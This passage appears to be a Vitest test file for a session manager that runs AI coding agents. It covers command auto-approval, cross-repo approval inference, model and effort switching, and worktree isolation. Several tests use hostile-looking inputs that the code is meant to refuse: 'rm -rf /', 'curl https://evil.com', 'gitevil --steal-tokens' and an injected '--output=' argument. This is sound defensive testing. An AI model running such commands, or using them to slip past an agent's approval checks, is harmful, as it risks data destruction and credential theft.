      ;sm.approvalManager.addRepoApproval('/tmp/repo-f', { pattern: 'cat *' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-f', 'Bash', { command: 'cat package.json' })).toBe(true)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-f', 'Bash', { command: 'cat' })).toBe(true)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-f', 'Bash', { command: 'rm file.txt' })).toBe(false)
    })

    it('handles empty command gracefully', () => {
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-g', 'Bash', { command: '' })).toBe(false)
      expect(sm.approvalManager.checkAutoApproval('/tmp/repo-g', 'Bash', {})).toBe(false)
    })

    it('auto-approves a tool approved in 5+ other repos (cross-repo inference)', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-1', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-2', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-3', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-4', { tool: 'Write' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-5', { tool: 'Write' })

      // Write was never approved for xrepo-6, but 5 other repos have it
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-6', 'Write', {})).toBe(true)
    })

    it('does not cross-repo approve a tool approved in fewer than 5 other repos', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-solo1', { tool: 'NotebookEdit' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-solo2', { tool: 'NotebookEdit' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-solo3', { tool: 'NotebookEdit' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-solo4', { tool: 'NotebookEdit' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-other', 'NotebookEdit', {})).toBe(false)
    })

    it('auto-approves a Bash command approved in 5+ other repos', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-a', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-b', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-c', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d', { command: 'npm test' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-e', { command: 'npm test' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-f', 'Bash', { command: 'npm test' })).toBe(true)
    })

    it('cross-repo inference works with prefix matching for safe commands', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-p1', { command: 'git diff HEAD' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-p2', { command: 'git diff --staged' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-p3', { command: 'git diff origin' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-p4', { command: 'git diff HEAD~1' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-p5', { command: 'git diff develop' })

      // Different git diff variant, but prefix matches in 5 repos
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-p6', 'Bash', { command: 'git diff main' })).toBe(true)
    })

    it('cross-repo inference works with pattern matching', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-pat1', { pattern: 'cat *' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-pat2', { pattern: 'cat *' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-pat3', { pattern: 'cat *' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-pat4', { pattern: 'cat *' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-pat5', { pattern: 'cat *' })

      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-pat6', 'Bash', { command: 'cat README.md' })).toBe(true)
    })

    it('cross-repo inference does not apply for dangerous commands', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d1', { command: 'rm /tmp/x' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d2', { command: 'rm /tmp/x' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d3', { command: 'rm /tmp/x' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d4', { command: 'rm /tmp/x' })
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-d5', { command: 'rm /tmp/x' })

      // Exact match works cross-repo
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-d6', 'Bash', { command: 'rm /tmp/x' })).toBe(true)
      // But different rm command does NOT — dangerous prefix not expanded
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-d6', 'Bash', { command: 'rm -rf /' })).toBe(false)
    })

    it('does not count the same repo in cross-repo threshold', () => {
      ;sm.approvalManager.addRepoApproval('/tmp/xrepo-self', { tool: 'Agent' })
      // Only 1 repo has it — should not self-count as 2
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-self', 'Agent', {})).toBe(true) // direct match
      expect(sm.approvalManager.checkAutoApproval('/tmp/xrepo-new', 'Agent', {})).toBe(false) // only 1 other repo
    })
  })

  describe('derivePattern()', () => {
    it('returns a pattern for a single-token safe command', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: 'cat /etc/hosts' })).toBe('cat *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'ls -la /tmp' })).toBe('ls *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'grep -r foo' })).toBe('grep *')
    })

    it('returns a pattern for a two-token safe command', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: 'git diff HEAD' })).toBe('git diff *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'npm run build' })).toBe('npm run *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'cargo test --release' })).toBe('cargo test *')
    })

    it('returns null for non-Bash tools', () => {
      expect(sm.approvalManager.derivePattern('Read', { file: '/tmp/x' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Write', {})).toBeNull()
    })

    it('returns null for dangerous commands', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: 'rm -rf /' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'sudo apt install' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'curl https://evil.com' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'docker run --rm ubuntu' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'git push origin main' })).toBeNull()
    })

    it('returns null for code executors (arbitrary code risk)', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: 'node script.js' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'npx create-react-app my-app' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'python script.py' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'python3 -c "import os"' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'deno run server.ts' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'bun script.ts' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', { command: 'pm2 start app.js' })).toBeNull()
    })

    it('still returns patterns for safe two-token subcommands of restricted CLIs', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: 'bun run dev' })).toBe('bun run *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'bun test --watch' })).toBe('bun test *')
      expect(sm.approvalManager.derivePattern('Bash', { command: 'pip install requests' })).toBe('pip install *')
    })

    it('returns null for empty command', () => {
      expect(sm.approvalManager.derivePattern('Bash', { command: '' })).toBeNull()
      expect(sm.approvalManager.derivePattern('Bash', {})).toBeNull()
    })
  })

  describe('setModel()', () => {
    it('returns false for unknown sessionId', () => {
      expect(sm.setModel('no-such-id', 'gpt-4')).toBe(false)
    })

    it('returns true and sets model on existing session', () => {
      const s = sm.create('test', '/tmp')
      const result = sm.setModel(s.id, 'opus')
      expect(result).toBe(true)
      expect(s.model).toBe('opus')
    })

    it('sets model to undefined when empty string passed', () => {
      const s = sm.create('test', '/tmp')
      s.model = 'opus'
      sm.setModel(s.id, '')
      expect(s.model).toBeUndefined()
    })

    it('restarts Claude when process is alive and model is changing', async () => {
      const s = sm.create('test', '/tmp', { model: 'opus' })
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      // Spy on the coordinator's requestReconfigure to verify it's called
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')
        .mockResolvedValue(true)

      sm.setModel(s.id, 'sonnet')

      // requestReconfigure is called with a callback that sets the model
      expect(reconfigSpy).toHaveBeenCalledWith(expect.any(Function))

      // Verify the callback sets the model
      const applyFn = reconfigSpy.mock.calls[0][0]
      applyFn()
      expect(s.model).toBe('sonnet')

      reconfigSpy.mockRestore()
    })

    it('reconfigures when model was previously undefined and process is alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')
        .mockResolvedValue(true)

      sm.setModel(s.id, 'sonnet')

      // Should reconfigure because the process is alive
      expect(reconfigSpy).toHaveBeenCalledOnce()

      // Verify the callback sets the model
      const applyFn = reconfigSpy.mock.calls[0][0]
      applyFn()
      expect(s.model).toBe('sonnet')

      reconfigSpy.mockRestore()
    })

    it('does NOT restart when process is not alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(false)
      s.claudeProcess = cp

      const stopWaitSpy = vi.spyOn(sm, 'stopClaudeAndWait')

      sm.setModel(s.id, 'sonnet')

      expect(stopWaitSpy).not.toHaveBeenCalled()
      stopWaitSpy.mockRestore()
    })

    it('applies an effort given with the model in the same restart', () => {
      const s = sm.create('test', '/tmp', { model: 'opus' })
      s.claudeProcess = fakeClaudeProcess(true) as never
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setModel(s.id, 'sonnet', 'high')

      expect(reconfigSpy).toHaveBeenCalledOnce()
      reconfigSpy.mock.calls[0][0]()
      expect(s.model).toBe('sonnet')
      expect(s.effort).toBe('high')
    })

    it('leaves effort alone when none is given, and clears it on null', () => {
      const s = sm.create('test', '/tmp', { model: 'opus', effort: 'max' })
      sm.setModel(s.id, 'sonnet')
      expect(s.effort).toBe('max')
      sm.setModel(s.id, 'haiku', null)
      expect(s.effort).toBeUndefined()
    })
  })

  describe('setEffort()', () => {
    it('returns false for unknown sessionId', () => {
      expect(sm.setEffort('no-such-id', 'high')).toBe(false)
    })

    it('assigns directly when no process is running', () => {
      const s = sm.create('test', '/tmp')
      expect(sm.setEffort(s.id, 'high')).toBe(true)
      expect(s.effort).toBe('high')
      sm.setEffort(s.id, null)
      expect(s.effort).toBeUndefined()
    })

    it('restarts a live process that only takes effort at spawn (Claude)', () => {
      const s = sm.create('test', '/tmp')
      s.claudeProcess = fakeClaudeProcess(true) as never
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setEffort(s.id, 'xhigh')

      expect(reconfigSpy).toHaveBeenCalledOnce()
      expect(s.effort).toBeUndefined()
      reconfigSpy.mock.calls[0][0]()
      expect(s.effort).toBe('xhigh')
    })

    it('applies live, without a restart, when the process supports setEffort (Codex)', () => {
      const s = sm.create('test', '/tmp', { provider: 'codex' })
      const setEffort = vi.fn()
      s.claudeProcess = { ...fakeClaudeProcess(true), setEffort } as never
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setEffort(s.id, 'high')

      expect(reconfigSpy).not.toHaveBeenCalled()
      expect(setEffort).toHaveBeenCalledWith('high')
      expect(s.effort).toBe('high')
    })

    it('waits for a running Claude turn to finish before restarting', () => {
      const s = sm.create('test', '/tmp')
      s.claudeProcess = fakeClaudeProcess(true) as never
      s.isProcessing = true
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setEffort(s.id, 'low')
      sm.setEffort(s.id, 'max')

      // Recorded, but the turn is not interrupted.
      expect(reconfigSpy).not.toHaveBeenCalled()
      expect(s.effort).toBe('max')

      ;(sm as any).handleClaudeResult(s, s.id, 'done', false)

      // One restart for the whole burst, on the last level picked.
      expect(reconfigSpy).toHaveBeenCalledOnce()
      reconfigSpy.mock.calls[0][0]()
      expect(s.effort).toBe('max')
      expect(s._configRestartPending).toBe(false)
    })

    it('drops a deferred effort restart when the process has already exited', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp as never
      s.isProcessing = true
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setEffort(s.id, 'high')
      s.claudeProcess = fakeClaudeProcess(false) as never
      ;(sm as any).handleClaudeResult(s, s.id, 'done', false)

      // The next spawn reads session.effort anyway.
      expect(reconfigSpy).not.toHaveBeenCalled()
      expect(s.effort).toBe('high')
      expect(s._configRestartPending).toBe(false)
    })

    it('is a no-op when the effort is unchanged', () => {
      const s = sm.create('test', '/tmp', { effort: 'high' })
      s.claudeProcess = fakeClaudeProcess(true) as never
      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure').mockResolvedValue(true)

      sm.setEffort(s.id, 'high')

      expect(reconfigSpy).not.toHaveBeenCalled()
    })
  })

  describe('setProvider()', () => {
    it('clears a model when switching harnesses but retains it when reselecting the same one', () => {
      const s = sm.create('Joe', '/tmp', { source: 'orchestrator', provider: 'codex', model: 'codex-model' })
      sm.setProvider(s.id, 'codex')
      expect(s.model).toBe('codex-model')
      sm.setProvider(s.id, 'opencode')
      expect(s.provider).toBe('opencode')
      expect(s.model).toBeUndefined()
    })

    it('calls coordinator.requestReconfigure when process is alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')
        .mockResolvedValue(true)

      sm.setProvider(s.id, 'openai' as any)

      expect(reconfigSpy).toHaveBeenCalledWith(expect.any(Function))

      // Verify the callback sets the provider and clears claudeSessionId
      const applyFn = reconfigSpy.mock.calls[0][0]
      applyFn()
      expect(s.provider).toBe('openai')
      expect(s.claudeSessionId).toBeNull()

      reconfigSpy.mockRestore()
    })

    it('does NOT call coordinator when process is not alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(false)
      s.claudeProcess = cp

      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')

      sm.setProvider(s.id, 'openai' as any)

      expect(reconfigSpy).not.toHaveBeenCalled()
      expect(s.provider).toBe('openai')

      reconfigSpy.mockRestore()
    })
  })

  describe('setPermissionMode()', () => {
    it('calls coordinator.requestReconfigure when process is alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')
        .mockResolvedValue(true)

      sm.setPermissionMode(s.id, 'bypassPermissions')

      expect(reconfigSpy).toHaveBeenCalledWith(expect.any(Function))

      // Verify the callback sets the permission mode
      const applyFn = reconfigSpy.mock.calls[0][0]
      applyFn()
      expect(s.permissionMode).toBe('bypassPermissions')

      reconfigSpy.mockRestore()
    })

    it('does NOT call coordinator when process is not alive', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(false)
      s.claudeProcess = cp

      const reconfigSpy = vi.spyOn(s.coordinator, 'requestReconfigure')

      sm.setPermissionMode(s.id, 'bypassPermissions')

      expect(reconfigSpy).not.toHaveBeenCalled()
      expect(s.permissionMode).toBe('bypassPermissions')

      reconfigSpy.mockRestore()
    })
  })

  describe('sendInput() coordinator integration', () => {
    it('calls coordinator.clearUserStopped', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp

      const clearSpy = vi.spyOn(s.coordinator, 'clearUserStopped')

      sm.sendInput(s.id, 'hello')

      expect(clearSpy).toHaveBeenCalled()
      clearSpy.mockRestore()
    })
  })

  describe('finalizeResult() coordinator integration', () => {
    it('calls coordinator.cancelApiRetry on successful result', () => {
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp
      ;(s as any)._lastUserInput = 'test'

      const cancelSpy = vi.spyOn(s.coordinator, 'cancelApiRetry')

      // Call finalizeResult via handleClaudeResult with a non-error result
      ;(sm as any).handleClaudeResult(s, s.id, 'success result', false)

      expect(cancelSpy).toHaveBeenCalled()
      cancelSpy.mockRestore()
    })
  })

  describe('handleApiRetry() coordinator integration', () => {
    it('delegates timer to coordinator.scheduleApiRetry', () => {
      vi.useFakeTimers()
      const s = sm.create('test', '/tmp')
      const cp = fakeClaudeProcess(true)
      s.claudeProcess = cp
      ;(s as any)._lastUserInput = 'test input'
      ;(s as any)._lastUserInputAt = Date.now()

      const scheduleSpy = vi.spyOn(s.coordinator, 'scheduleApiRetry')

      // Trigger a retryable API error
      ;(sm as any).handleClaudeResult(s, s.id, 'API error: overloaded', true)

      expect(scheduleSpy).toHaveBeenCalledWith(expect.any(Number), expect.any(Function))

      scheduleSpy.mockRestore()
      vi.useRealTimers()
    })
  })

  describe('handleClaudeResult API retry', () => {
    it('broadcasts exhaustion message after MAX_API_RETRIES', () => {
      vi.useFakeTimers()
      const s = sm.create('retry-exhaust', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any)._apiRetry.count = 3 // MAX_API_RETRIES is 3
      ;(session as any)._lastUserInput = 'test input'
      ;(session as any).claudeProcess = fakeClaudeProcess()

      const ws = fakeWs()
      sm.join(s.id, ws)

      // Simulate a retryable error result with retries exhausted
      ;(sm as any).handleClaudeResult(session, s.id, 'API error: overloaded', true)

      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      const errorMsg = messages.find((m: any) => m.subtype === 'error' && m.text?.includes('retries'))
      expect(errorMsg).toBeDefined()
      expect(errorMsg.text).toContain('3 retries')

      // Retry counter should be reset
      expect((session as any)._apiRetry.count).toBe(0)
      vi.useRealTimers()
    })
  })

  describe('matchesAllowedTools', () => {
    let sm: SessionManager

    beforeEach(() => {
      sm = new SessionManager()
    })

    function match(allowedTools: string[], toolName: string, toolInput: Record<string, unknown>): boolean {
      return (sm as any).promptRouter.matchesAllowedTools(allowedTools, toolName, toolInput)
    }

    it('matches simple tool names', () => {
      expect(match(['WebFetch', 'Read'], 'WebFetch', {})).toBe(true)
      expect(match(['WebFetch', 'Read'], 'Read', {})).toBe(true)
      expect(match(['WebFetch', 'Read'], 'Write', {})).toBe(false)
    })

    it('matches Bash prefix patterns with word boundary', () => {
      expect(match(['Bash(curl:*)'], 'Bash', { command: 'curl https://example.com' })).toBe(true)
      expect(match(['Bash(curl:*)'], 'Bash', { command: 'curl' })).toBe(true)
    })

    it('rejects Bash commands that share a prefix but are different commands', () => {
      // This was the critical bug: 'curl-malicious' should NOT match 'Bash(curl:*)'
      expect(match(['Bash(curl:*)'], 'Bash', { command: 'curl-malicious-binary' })).toBe(false)
      expect(match(['Bash(git:*)'], 'Bash', { command: 'gitevil --steal-tokens' })).toBe(false)
    })

    it('handles leading whitespace in commands', () => {
      expect(match(['Bash(curl:*)'], 'Bash', { command: '  curl https://example.com' })).toBe(true)
    })

    it('rejects non-matching tool name in parameterized pattern', () => {
      expect(match(['Bash(curl:*)'], 'Read', { command: 'curl foo' })).toBe(false)
    })

    it('handles empty/missing command', () => {
      expect(match(['Bash(curl:*)'], 'Bash', {})).toBe(false)
      expect(match(['Bash(curl:*)'], 'Bash', { command: '' })).toBe(false)
    })
  })

  describe('getDiff', () => {
    it('returns diff_error when session not found', async () => {
      const sm = new SessionManager()
      const result = await sm.getDiff('nonexistent-session')
      expect(result).toEqual({ type: 'diff_error', message: 'Session not found', scope: 'all' })
    })

    it('delegates to diffManager.getDiff with session workingDir', async () => {
      const sm = new SessionManager()
      const s = sm.create('test-session', '/tmp/test-repo')
      const diffManager = (sm as any).diffManager
      const mockResult = { type: 'diff_result' as const, files: [] }
      const spy = vi.spyOn(diffManager, 'getDiff').mockResolvedValue(mockResult)

      const result = await sm.getDiff(s.id, 'all')

      expect(spy).toHaveBeenCalledWith('/tmp/test-repo', 'all', undefined)
      expect(result).toEqual(mockResult)
    })

    it("prefers the user's review base over the worktree's creation base", async () => {
      const sm = new SessionManager()
      const s = sm.create('base', '/tmp/test-repo')
      const spy = vi.spyOn((sm as any).diffManager, 'getDiff').mockResolvedValue({ type: 'diff_result' })

      s.worktreeBase = 'main'
      await sm.getDiff(s.id, 'branch')
      s.reviewBase = 'release/1.2'
      await sm.getDiff(s.id, 'committed')

      expect(spy).toHaveBeenNthCalledWith(1, '/tmp/test-repo', 'branch', { ref: 'main', source: 'worktree' })
      expect(spy).toHaveBeenNthCalledWith(2, '/tmp/test-repo', 'committed', { ref: 'release/1.2', source: 'user' })
    })

    it("uses the open pull request's base before the worktree's, but never over the user's", async () => {
      const sm = new SessionManager()
      const s = sm.create('base-pr', '/tmp/test-repo')
      const spy = vi.spyOn((sm as any).diffManager, 'getDiff').mockResolvedValue({ type: 'diff_result' })
      s.worktreeBase = 'main'
      mockCachedPrBaseFor.mockResolvedValue('develop')

      await sm.getDiff(s.id, 'branch')
      await sm.getDiff(s.id, 'all')
      s.reviewBase = 'release/1.2'
      await sm.getDiff(s.id, 'branch')

      expect(spy).toHaveBeenNthCalledWith(1, '/tmp/test-repo', 'branch', { ref: 'develop', source: 'pr' })
      expect(spy).toHaveBeenNthCalledWith(2, '/tmp/test-repo', 'all', undefined)
      expect(spy).toHaveBeenNthCalledWith(3, '/tmp/test-repo', 'branch', { ref: 'release/1.2', source: 'user' })
    })

    it('clears the review base without consulting git', async () => {
      const sm = new SessionManager()
      const s = sm.create('base-clear', '/tmp/test-repo')
      s.reviewBase = 'develop'
      mockExecFile.mockClear()

      expect(await sm.setReviewBase(s.id, null)).toBeNull()

      expect(s.reviewBase).toBeUndefined()
      expect(mockExecFile).not.toHaveBeenCalled()
    })

    it('rejects a review base that is not a commit', async () => {
      const sm = new SessionManager()
      const s = sm.create('base-bad', '/tmp/test-repo')
      mockExecFile.mockImplementation((_c: string, _a: string[], _o: any, cb?: any) => {
        if (typeof cb === 'function') cb(new Error('unknown revision'), '', '')
        return { on: vi.fn() }
      })

      expect(await sm.setReviewBase(s.id, 'nope')).toContain('not a branch or commit')
      expect(await sm.setReviewBase(s.id, '--output=/tmp/x')).toContain('not a branch or commit')
      expect(s.reviewBase).toBeUndefined()
      mockExecFile.mockReset()
    })

    it('records the base a new worktree was created from', async () => {
      const sm = new SessionManager()
      const s = sm.create('wt-base', '/repos/myproject')
      mockPrepareWorktree.mockResolvedValue({ ok: true, path: '/repos/wt', branch: 'wt/x', repoRoot: '/repos/myproject', baseRef: 'main', reused: false })

      await sm.createWorktree(s.id, '/repos/myproject')

      expect(s.worktreeBase).toBe('main')
    })
  })

  // =====================================================================
  // Coverage expansion: worktree, client lifecycle, tool approval timeout
  // =====================================================================

  describe('createWorktree()', () => {
    const created = (path: string, extra: Record<string, unknown> = {}) => ({
      ok: true, path, branch: 'wt/x', repoRoot: '/repos/myproject', reused: false, ...extra,
    })

    it('points the session at the new worktree and returns its path', async () => {
      const s = sm.create('wt-test', '/repos/myproject')
      const wtPath = `/repos/myproject-wt-${s.id.slice(0, 8)}`
      mockPrepareWorktree.mockResolvedValue(created(wtPath))

      const result = await sm.createWorktree(s.id, '/repos/myproject')

      expect(result).toBe(wtPath)
      expect(s.workingDir).toBe(wtPath)
      expect(s.worktreePath).toBe(wtPath)
      expect(s.groupDir).toBe('/repos/myproject')
    })

    it('requests a generated wt/ branch owned by the session', async () => {
      const s = sm.create('wt-generated', '/repos/myproject')
      const shortId = s.id.slice(0, 8)
      mockPrepareWorktree.mockResolvedValue(created('/repos/wt'))

      await sm.createWorktree(s.id, '/repos/myproject')

      expect(mockPrepareWorktree).toHaveBeenCalledWith({
        sourceDir: '/repos/myproject',
        ownerId: shortId,
        branch: `wt/${shortId}`,
        generatedBranch: true,
        baseBranch: undefined,
        ownedPath: undefined,
      })
    })

    it('passes a caller-supplied branch as not generated, with its base', async () => {
      const s = sm.create('wt-target', '/repos/myproject')
      mockPrepareWorktree.mockResolvedValue(created('/repos/wt'))

      await sm.createWorktree(s.id, '/repos/myproject', 'fix/my-feature', 'develop')

      expect(mockPrepareWorktree).toHaveBeenCalledWith(expect.objectContaining({
        branch: 'fix/my-feature',
        generatedBranch: false,
        baseBranch: 'develop',
      }))
    })

    it("offers the session's existing worktree for reuse", async () => {
      const s = sm.create('wt-reuse', '/repos/myproject')
      s.worktreePath = '/repos/myproject-wt-existing'
      mockPrepareWorktree.mockResolvedValue(created('/repos/myproject-wt-existing', { reused: true }))

      await sm.createWorktree(s.id, '/repos/myproject-wt-existing')

      expect(mockPrepareWorktree).toHaveBeenCalledWith(expect.objectContaining({ ownedPath: '/repos/myproject-wt-existing' }))
    })

    it('returns null and leaves the session unchanged on failure', async () => {
      const s = sm.create('wt-fail', '/repos/myproject')
      mockPrepareWorktree.mockResolvedValue({ ok: false, code: 'git_failed', message: 'boom' })

      const result = await sm.createWorktree(s.id, '/repos/myproject')

      expect(result).toBeNull()
      expect(s.workingDir).toBe('/repos/myproject')
      expect(s.worktreePath).toBeUndefined()
    })

    it('exposes the failure reason through prepareSessionWorktree', async () => {
      const s = sm.create('wt-reason', '/repos/myproject')
      mockPrepareWorktree.mockResolvedValue({ ok: false, code: 'branch_in_use', message: 'Branch x is already checked out at /y.' })

      const result = await sm.prepareSessionWorktree(s.id, '/repos/myproject')

      expect(result).toEqual({ ok: false, code: 'branch_in_use', message: 'Branch x is already checked out at /y.' })
    })

    it('returns null for unknown session without touching git', async () => {
      const result = await sm.createWorktree('nonexistent', '/repos/myproject')

      expect(result).toBeNull()
      expect(mockPrepareWorktree).not.toHaveBeenCalled()
    })

    it('does not resurrect a session deleted while the worktree was being created', async () => {
      const s = sm.create('wt-deleted', '/repos/myproject')
      let finish!: (v: unknown) => void
      mockPrepareWorktree.mockReturnValue(new Promise(r => { finish = r }))

      const pending = sm.createWorktree(s.id, '/repos/myproject')
      sm.delete(s.id)
      finish(created('/repos/wt'))
      await pending

      expect(sm.get(s.id)).toBeUndefined()
      expect(s.worktreePath).toBeUndefined()
    })
  })

  describe('durable isolation', () => {
    const created = (path: string) => ({ ok: true, path, branch: 'fix/thing', repoRoot: '/repos/myproject', reused: false })
    const failed = { ok: false, code: 'git_failed', message: 'git worktree add failed' }

    it('marks a session created with useWorktree as isolated and preparing', () => {
      const s = sm.create('iso', '/repos/myproject', { useWorktree: true })

      expect(s.executionMode).toBe('isolated')
      expect(s.worktreeState).toBe('preparing')
      expect(sm.list().find(i => i.id === s.id)).toMatchObject({ executionMode: 'isolated', worktreeState: 'preparing' })
    })

    it('records the worktree as ready with its branch on success', async () => {
      const s = sm.create('iso-ok', '/repos/myproject', { useWorktree: true })
      mockPrepareWorktree.mockResolvedValue(created('/repos/myproject-wt-1'))

      await sm.prepareSessionWorktree(s.id, '/repos/myproject', 'fix/thing')

      expect(s.worktreeState).toBe('ready')
      expect(s.worktreeBranch).toBe('fix/thing')
      expect(s.worktreeError).toBeUndefined()
    })

    it('marks an isolated session failed, keeping it out of the shared checkout', async () => {
      const s = sm.create('iso-fail', '/repos/myproject', { useWorktree: true })
      mockPrepareWorktree.mockResolvedValue(failed)

      await sm.prepareSessionWorktree(s.id, '/repos/myproject')

      expect(s.worktreeState).toBe('failed')
      expect(s.worktreeError).toBe('git worktree add failed')
      expect(sm.startClaude(s.id)).toBe(false)
      expect(s.claudeProcess).toBeNull()
    })

    it('leaves a non-isolated session usable when moving to a worktree fails', async () => {
      const s = sm.create('move-fail', '/repos/myproject')
      mockPrepareWorktree.mockResolvedValue(failed)

      await sm.prepareSessionWorktree(s.id, '/repos/myproject')

      expect(s.executionMode).toBeUndefined()
      expect(s.worktreeState).toBeUndefined()
    })

    it('holds input while the worktree is unavailable and tells the client once', async () => {
      const s = sm.create('iso-held', '/repos/myproject', { useWorktree: true })
      mockPrepareWorktree.mockResolvedValue(failed)
      await sm.prepareSessionWorktree(s.id, '/repos/myproject')
      const ws = fakeWs()
      sm.join(s.id, ws)
      ws.send.mockClear()

      sm.sendInput(s.id, 'first')
      sm.sendInput(s.id, 'second')

      expect(s._heldInputs).toEqual(['first', 'second'])
      expect(s.claudeProcess).toBeNull()
      const errors = ws.send.mock.calls.map((c: any) => JSON.parse(c[0])).filter((m: any) => m.subtype === 'error')
      expect(errors).toHaveLength(1)
    })

    it('retries the worktree on its recorded branch and delivers held input as one message', async () => {
      const s = sm.create('iso-retry', '/repos/myproject', { useWorktree: true, groupDir: '/repos/myproject' })
      mockPrepareWorktree.mockResolvedValue(failed)
      await sm.prepareSessionWorktree(s.id, '/repos/myproject', 'fix/thing')
      s.worktreeBranch = 'fix/thing'
      s._heldInputs = ['first', 'second']
      mockPrepareWorktree.mockResolvedValue(created('/repos/myproject-wt-1'))
      const sendSpy = vi.spyOn(sm, 'sendInput').mockImplementation(() => {})

      const result = await sm.retryWorktree(s.id)

      expect(result.ok).toBe(true)
      expect(mockPrepareWorktree).toHaveBeenLastCalledWith(expect.objectContaining({
        sourceDir: '/repos/myproject', branch: 'fix/thing', generatedBranch: false,
      }))
      expect(s.worktreeState).toBe('ready')
      expect(sendSpy).toHaveBeenCalledOnce()
      expect(sendSpy).toHaveBeenCalledWith(s.id, 'first\n\nsecond')
      expect(s._heldInputs).toBeUndefined()
    })

    it('holds input sent while a new worktree is prepared, then delivers it once ready', async () => {
      const s = sm.create('iso-new', '/repos/myproject', { useWorktree: true })
      let finish!: (r: unknown) => void
